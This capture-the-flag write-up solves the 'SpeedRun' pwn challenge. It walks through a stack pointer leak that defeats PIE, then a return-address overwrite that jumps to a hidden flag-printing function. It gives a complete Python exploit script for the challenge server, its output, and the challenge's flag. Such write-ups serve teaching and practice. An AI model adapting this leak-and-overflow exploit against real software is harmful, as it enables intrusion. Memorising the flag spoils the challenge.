---
title: "SpeedRun"
ctf: "CNCC 2026"
date: 2026-06-25
category: pwn
difficulty: easy
points: 0
flag_format: "MPTC{...}"
author: "noovastack"
---

# SpeedRun

## Summary

A "100-hour RPG with an unskippable tutorial" service. The tutorial input has a
stack buffer overflow and there is a hidden `win()` function that opens and
prints `flag.txt`. The runner-tag prompt leaks a code pointer, defeating PIE, so
we redirect the tutorial's return address to `win()` — skipping the tutorial and
taking the world record.

## Solution

### Step 1: Recon

`checksec` on the stripped PIE binary: NX + Full RELRO + **No canary** + PIE.

Two useful primitives in the disassembly:

- The runner-tag handler echoes uninitialized stack memory (`Registered runner: %s`),
  which leaks a pointer to `main` (`PIE_base + 0x1532`) — beats PIE.
- The tutorial handler does `read(0, buf, 0x100)` into a `0x40`-byte stack buffer
  → overflow of the saved return address (offset **72**).
- A hidden function at offset **0x12a6** `open("flag.txt")` → `read` → `write`
  the contents — our `win()`.

### Step 2: Leak PIE base and overwrite the return address

Leak `main` from the runner-tag echo, compute the base, then overflow the
tutorial buffer with a **partial overwrite** of the return address (low 2 bytes)
to land on `win()`. No canary means a straight overflow works.

```python
#!/usr/bin/env python3
import socket, struct, sys

MAIN_OFFSET = 0x1532   # leaked pointer -> main
WIN_OFFSET  = 0x12A6   # hidden open/read/print flag.txt
TAG_LEN     = 56       # bytes echoed back -> leak follows
RET_OFFSET  = 72       # tutorial buffer -> saved RIP

HOST, PORT = '47.128.14.16', 1337
s = socket.create_connection((HOST, PORT), timeout=8)

def until(marker):
    buf = b''
    while marker not in buf:
        buf += s.recv(1)
    return buf

# 1) leak: send exactly TAG_LEN bytes, the echo prints our bytes + a stack pointer
until(b'Enter your runner tag: ')
s.sendall(b'A' * TAG_LEN)
leak = until(b'> ')
start = leak.index(b'A' * TAG_LEN) + TAG_LEN
main = int.from_bytes(leak[start:start + 6].ljust(8, b'\x00'), 'little')
base = main - MAIN_OFFSET
win  = base + WIN_OFFSET
print(f'[+] main={main:#x} base={base:#x} win={win:#x}')

# 2) overflow tutorial buffer, partial-overwrite saved RIP -> win()
s.sendall(b'B' * RET_OFFSET + struct.pack('<H', win & 0xffff))

# 3) read the flag
s.settimeout(2)
data = b''
try:
    while True:
        chunk = s.recv(4096)
        if not chunk:
            break
        data += chunk
except socket.timeout:
    pass
print(data.decode(errors='replace'))
```

Output (rerun against the redeployed instance at `47.128.14.16:1337` — same
binary, only the leaked PIE base changes each connection):

```
[+] main=0x57e69820e532 base=0x57e69820d000 win=0x57e69820e2a6
  Tutorial complete. Now play the actual game for 100 hours.

  WORLD RECORD ACHIEVED!
  Final time: 0:00:01
  Flag:MPTC{sw34ty_p4lms_fr4m3_p3rf3ct_n3w_pb}
```

## Flag

```
MPTC{sw34ty_p4lms_fr4m3_p3rf3ct_n3w_pb}
```
